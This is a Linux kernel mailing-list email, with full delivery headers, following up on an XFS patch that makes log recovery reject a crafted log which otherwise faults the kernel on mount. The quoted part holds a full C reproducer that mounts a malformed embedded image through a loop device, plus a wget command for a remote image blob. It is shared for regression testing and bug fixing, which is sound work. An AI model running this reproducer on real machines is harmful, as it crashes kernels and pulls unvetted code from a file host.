Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.214.178
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1798418604;
	b=f9nB2mWOhRNm1KD6FZ5vSJnDPdYuk/GiH9IkUlmsp3rmq+kwtP+yEkvXehDPmsAJBmZj
	 X1Jy4cdDQpxuqE6q5ihQW8sKRFYhd0VblSIeYzhSfLmGpMhHR5i+P0fiMB0nl1/ZGoJsk
	 Y8mcrDx8w67BiJJ/mFQw6S4KnfN/jNKBXmfCYn9n9VdBfNp6ECfm2uj5F7F1FgXlKqwen
	 9n5NtPrCiRLsXtoKCpQAxfigKhj9qwhELWyd9zc9j59gvkThaE62EIWnsI6obz4yQtrSb
	 3zw6hctR75HzjM17Kj4DVTtmo1G7wCjmkfbDSeOoPLu+vI9k8ov5tsrynma0s2n3p6g==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798418604;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:
	 MIME-Version:References:In-Reply-To:From:Date:X-Gm-Features:
	 Message-ID:Subject:To:Cc:Content-Type:Content-Transfer-Encoding;
	bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
	b=FT+PWJMq0Hb5iZUApmvZyMZSpebgxvEi1Tkea5gevJbun1iUn6epZL2M7Jr+wPZ8vrOA
	 Lt3onPqXrKcf9MdQAg/n7tAhniI8do9oj/18xK/NK/PnTMVHqN4X3aocvkrA1Oo2NSABy
	 1cx01Bq4cHUlkoJ1jINXJJoaZjagAMs06VvnLcpPoLNOMxc0LxC4pnQEJBuNWilZj2huZ
	 66c+2CkNFvS5h/MRI2kXHNnogK4ZH4+bo0okrdFvmi07GutZ4vok4l82RqNvkjhaxsRrV
	 wCS8pakKJOrVBK3QC0naQjJu9Y18LWlf8Lw7ZDK3pqquqoqbq06/Fy8v1LTJbMq8QwQ==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=asu.edu;
	spf=pass smtp.mailfrom=asu.edu;
	dkim=pass header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=QFZidaHz;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.214.178
Received: from mail-pl1-f178.google.com (mail-pl1-f178.google.com [209.85.214.178])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 085D2606A31F
	for <linux-kernel@vger.kernel.org>; Mon, 28 Dec 2026 00:43:22 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 085D2606A31F
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=asu.edu
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=asu.edu
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=QFZidaHz
Received: by mail-pl1-f178.google.com with SMTP id d9443c01a7336-2f74b3a1c2bso32914105ad.1
        for <linux-kernel@vger.kernel.org>; Sun, 27 Dec 2026 16:43:22 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1798418602; cv=none;
        d=google.com; s=arc-20260327;
        b=OCngpKZJX/j+b25vHRk8ONkJdbNOtl4Y/+juQcWDuCCGrm3dWv+CctyKZ1zXWNeH3h
         V8ahcbCtIh23AWWNPteybWhPp423VZou/1ZnLOutooeSEoofv7/VqT1ha83hg5osUQwf
         Pp0UEWKlSJ0Z3JESfLmJh8JUVsrETLtfZdTtkEjv7Rn/q7U4x3vJ3cRL2SgvCfbkO6uA
         KWfT8yhdHbSfDbj44KMdmn7Sn1RIP5onioP5hctQhXwDrgo2JoHg8caw9We8nPvqXNGd
         wHuJYG3VYTY+g4kgvQ1wcN3QZ09bLqavPhTlFGTV1H41s57Vtz+V6VIrDQkx7e8AhLUm
         YU9A==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=content-transfer-encoding:cc:to:subject:message-id:date:from
         :in-reply-to:references:mime-version:dkim-signature;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        fh=9HVJqdlCjE8Iz/3+v3TNP/jerAWDoQUGO4GzpY3f2V4=;
        b=SIAC87i/N+IjgEX9HBCMCAoS4Y1LoPZCfVdO6gp7AQhRNEE09e0q/tMdDuNkOtldTq
         0VewfobrTWeW8aeUVgZBoVHUe+oW+uOjn6AJZu3/sGQbj9riD0oVcpCSoIx66Mp1bDtJ
         tR+7PScwO5C4Ed65nnKx7CTkqSr3Li9v+Doq0H5GQTFMp8Xv/WKvu2ZGfKJzNHokidDg
         MWBdm2fZECE+1y4rosq0YxVCIikzF5xc5JJLLhCyic/WHbKwPV98YJP4NXiDXYs894el
         kyxqj2qJxEL695GB0FmINuZL60JSbKbTT+PZmEp60QgwQcF2ARwvC7TfMSrjaTwusU3L
         iOvg==;
        darn=vger.kernel.org
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=asu.edu; s=google; t=1798418602; x=1799023402; darn=vger.kernel.org;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:from:to:cc:subject
         :date:message-id:reply-to:content-type;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        b=QFZidaHzeU/tDsLL3kxRlrYDMIHpmvaoASpBj0F3eDAbAsbQ6Fp4Tx8T14B4wAA+2c
         awKjOZkk7XXjP3t6q79jAFaCc2bxL1+yi6Ah7JSQyQHAASkopGOBV2r04u0b/Gwx+ZR5
         2zVdyl1hqap5PhQg0d3IOUkKy+I63isiwUuFWmHbrhXdjhwZ8mdxuduxCMaqmNZNez/9
         ZfuPwzGUlpbz1VTYHmumOIBZFmFHyrom+TqAaxTvqjq5U3J7AwXCsNUY2V1RcZDCoA0g
         ryv1Z+cgGnJvIy6afb6hctakaCYvfqesf+lc1zXB/WjZe6KvTx4B0rcEFmcSBGWqH/xP
         Q/Uw==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798418602; x=1799023402;
        h=content-transfer-encoding:content-type:cc:to:subject:message-id
         :date:from:in-reply-to:references:mime-version:x-gm-gg
         :x-gm-message-state:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=HJ2uh2fMWWcvZAfTW892RGLJIYeui9zM0bQ2sCNfyGk=;
        b=0I6FCYOEp2C/M8ozWt7zEEKdvxhGxZe1z2iNsEaBMwWY5S/tT6gUh9MX4oBpyS6c+P
         D0BUXhUk4O0F2VYlJfx+BCpOGyKN3LxPJH00Efd7mlG558bpijkdk/edcqN82WNzGyDQ
         8SlNZODVc7WFUEQyp7wfFUXipXgyYsaU+NqngUAP5xzmVrEFmiJ+qQZToGB0LOsqwiEM
         ok81/H1nqBrTLvu1VphNMBqldJ72MeV60jr1tJEtyBecuyP1DF8f01976Mu/cCiuKZYd
         QCyO/av0xNRtvowwzwg9uqxFJ8sS9uSWxw4dOnyu1JJY4sKFIjxXCghM18LlWoZCq5Kx
         09LA==
X-Forwarded-Encrypted: i=1; AL+hErGZtYw0+P9vav9yo3gmOXWYSWK7W0QtChmzqyb/VcCmYyp95JbUImQ4lpJSs8MA4zfc/QLW9rw9dNdheZE=@vger.kernel.org
X-Gm-Message-State: AB4q+uGTVgZz4iayYWb55oqxbQ/CTCaETcuXKYnTcgd3M9OVoZKFVkjw
	ZJCgY9A+OTl3qi+4TMQ5dAeKbI6SOkBczcHKEBb+IBJe/oLH6livpG3/KGaBisjfISpBlw1Dr0c
	K1yyRMj1i4selB1ReI5WrN64Ndrmwf3G+VrECs6zQ
X-Gm-Gg: AZFdTZcZBe8Q/5c1rL55XXmoS5sbcIHxcWdU93h8lOqZQaVUBJ7B4BfpAj8pPz7s3Af
	m9mnZ+rxSVdCSXs1uf3zHVaZ2N9r5r64+35lwzpd9WU6DoHfR0eyJXn865qcwLt5WkOHZa+Snq9
	K3deJBcHPcONlOwvqqCvqp0FXHj8vTERnNbsBXoHZjIXtn3UKdYiMFImzie7KcxbmtbvnNVBn2r
	wooHDqlt+BdEZBpjx64LAKGzqxHBy/VKmdj5HAG7SxFcLGBNaSdS7UBucyndG5HhfzDMBA1r0Gx
	6mFGlFA3q9OD/5WtFZ2F/kANU/lQjd5RrMiyG+dW4hybVRpZBFXL4Tnp3JRtBrBACuCfgQftw4n
	0ihiilKP0dnxH1Altt/7HBMQBK89hPHB2wP22Lffh6QdLLlZeEwiSAhNqH5qSKcOBKuAUwMAM8m
	YB+87+dhlzNnZZ/J6fKuSy9IdAijviWSLYTQ==
X-Received: by 2002:a17:90b:560d:b0:3bc:c13:ebce with SMTP id
 98e67ed59e1d1-3bc0c13ed26mr9731021a91.57.1798418602262; Sun, 27 Dec 2026
 16:43:22 -0800 (PST)
X-Mailing-List: linux-kernel@vger.kernel.org
List-Id: <linux-kernel.vger.kernel.org>
List-Post: <mailto:linux-kernel@vger.kernel.org>
List-Help: <mailto:linux-kernel+help@vger.kernel.org>
List-Subscribe: <mailto:linux-kernel+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-kernel+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-kernel+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
References: <20260712220854.3131445-1-xmei5@asu.edu> <alSr3bJ8yow3ID9K@infradead.org>
 <CAPpSM+QN-6pgBYLfyYVmBr1b1gXsuOgTci-4V8qwd4wewzf4Mw@mail.gmail.com>
In-Reply-To: <CAPpSM+QN-6pgBYLfyYVmBr1b1gXsuOgTci-4V8qwd4wewzf4Mw@mail.gmail.com>
From: Xiang Mei <xmei5@asu.edu>
Date: Sun, 27 Dec 2026 17:43:11 -0700
X-Gm-Features: Aa3M54oZjKJ53mCS99pfqF7HKAXGUmIL3fKLucu1ZAHMFuCuE-5stIRkhhyfNSY
Message-ID: <CAPpSM+RhYHhzpjMb2C2wUAdDRrz7GhZgyj2=gET_y5Txd_fLFg@mail.gmail.com>
Subject: Re: [PATCH] xfs: reject log continuation for a header-only item in recovery
To: Christoph Hellwig <hch@infradead.org>
Cc: Carlos Maiolino <cem@kernel.org>, linux-xfs@vger.kernel.org, linux-kernel@vger.kernel.org, 
	bestswngs@gmail.com
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

On Tue, Jul 14, 2026 at 6:02=E2=80=AFPM Xiang Mei <xmei5@asu.edu> wrote:
>
> On Mon, Jul 13, 2026 at 2:12=E2=80=AFAM Christoph Hellwig <hch@infradead.=
org> wrote:
> >
> > On Sun, Jul 12, 2026 at 03:08:54PM -0700, Xiang Mei wrote:
> > > On an XLOG_WAS_CONT_TRANS op, xlog_recover_add_to_cont_trans() extend=
s the
> > > tail item's last region via item->ri_buf[item->ri_cnt-1] without chec=
king
> > > that the item has one. A header-only item, created by
> > > xlog_recover_add_to_trans() when a transaction's first op is a bare
> > > sizeof(struct xfs_trans_header) op carrying XFS_TRANS_HEADER_MAGIC, s=
its on
> > > r_itemq with ri_cnt =3D=3D 0 and ri_buf =3D=3D NULL. A crafted log wh=
ose ops are
> > > XLOG_START_TRANS, that header op, then XLOG_WAS_CONT_TRANS thus
> > > dereferences ((struct kvec *)NULL)[-1] and faults during mount(2) log
> > > recovery of an untrusted XFS image.
> > >
> > > A valid XLOG_WAS_CONT_TRANS only follows a region written with
> > > XLOG_CONTINUE_TRANS, so ri_cnt >=3D 1 always holds for a real log. Re=
ject the
> > > ri_cnt =3D=3D 0 case as corruption with -EFSCORRUPTED, which the call=
er already
> > > propagates to abort recovery.
> >
> > Looks good:
> >
> > Reviewed-by: Christoph Hellwig <hch@lst.de>
> >
> > Can you share your code to generate these malformed logs?  Because it
> > would be really useful  to test these conditions regularly in xfstests.=
.
> >
>
> Of course. Here is some information to reproduce the bug:
>
> 1. CONFIGS:
> ```
> CONFIG_XFS_FS=3Dy
> CONFIG_BLK_DEV_LOOP=3Dy
> CONFIG_BLK_DEV_LOOP_MIN_COUNT=3D0
> CONFIG_TMPFS=3Dy
> CONFIG_KASAN=3Dy
> CONFIG_KASAN_INLINE=3Dy
> ```
>
> 2. Reproducer (gcc ./exp.c -o ./exploit -lpthread -static -lz -w)
> ```c
> #define _GNU_SOURCE
> #include <stdio.h>
> #include <stdlib.h>
> #include <string.h>
> #include <fcntl.h>
> #include <unistd.h>
> #include <errno.h>
> #include <sys/ioctl.h>
> #include <sys/mount.h>
> #include <sys/stat.h>
> #include <sys/types.h>
> #include <sys/sysmacros.h>
> #include <linux/loop.h>
> #include <zlib.h>
>
> #include "img_blob.h"
>
> #define IMG_PATH  "/tmp/poc.img"
> #define MNT_PATH  "/tmp/mnt"
>
> static void die(const char *m) { perror(m); exit(1); }
>
> static void inflate_image(void)
> {
>     unsigned char *out =3D malloc(IMG_ORIG_SIZE);
>     if (!out) die("malloc");
>
>     z_stream zs;
>     memset(&zs, 0, sizeof(zs));
>     zs.next_in =3D (unsigned char *)img_gz;
>     zs.avail_in =3D img_gz_len;
>     zs.next_out =3D out;
>     zs.avail_out =3D IMG_ORIG_SIZE;
>
>     if (inflateInit2(&zs, 15 + 16) !=3D Z_OK) die("inflateInit2");
>     if (inflate(&zs, Z_FINISH) !=3D Z_STREAM_END) die("inflate");
>     inflateEnd(&zs);
>
>     int fd =3D open(IMG_PATH, O_RDWR | O_CREAT | O_TRUNC, 0644);
>     if (fd < 0) die("open img");
>     if (write(fd, out, zs.total_out) !=3D (ssize_t)zs.total_out) die("wri=
te img");
>     close(fd);
>     free(out);
> }
>
> int main(void)
> {
>     char loopdev[64];
>
>     inflate_image();
>     mkdir(MNT_PATH, 0755);
>
>     int ctl =3D open("/dev/loop-control", O_RDWR);
>     int devnr =3D ioctl(ctl, LOOP_CTL_GET_FREE);
>     close(ctl);
>     snprintf(loopdev, sizeof(loopdev), "/dev/loop%d", devnr);
>
>     int filefd =3D open(IMG_PATH, O_RDWR);
>     if (filefd < 0) die("open img for loop");
>
>     int loopfd =3D open(loopdev, O_RDWR);
>     if (loopfd < 0) die("open loopdev");
>     if (ioctl(loopfd, LOOP_SET_FD, filefd) < 0) die("LOOP_SET_FD");
>     close(filefd);
>
>     mount(loopdev, MNT_PATH, "xfs", 0, "");
>
>     umount(MNT_PATH);
>     ioctl(loopfd, LOOP_CLR_FD, 0);
>     close(loopfd);
>     return 0;
> }
>
> ```
>
> Please compile after `wget https://filebin.net/68g43o706i6a5qw5/img_blob.=
h`
> Please tell me if you need more information to reproduce the bug.
>
> Xiang

Hi XFS maintainers,

Just a gentle follow-up on this patch. I confirmed that the crash is
still reproducible on the latest XFS upstream, even after Weiming's
patch landed:
2094dab19d45 ("xfs: fail recovery on a committed log item with no regions")
As mentioned earlier, the two patches address different recovery paths
and are complementary.

Thanks for your time and review! I'd be happy to address them and send
a revised version if needed.

Xiang
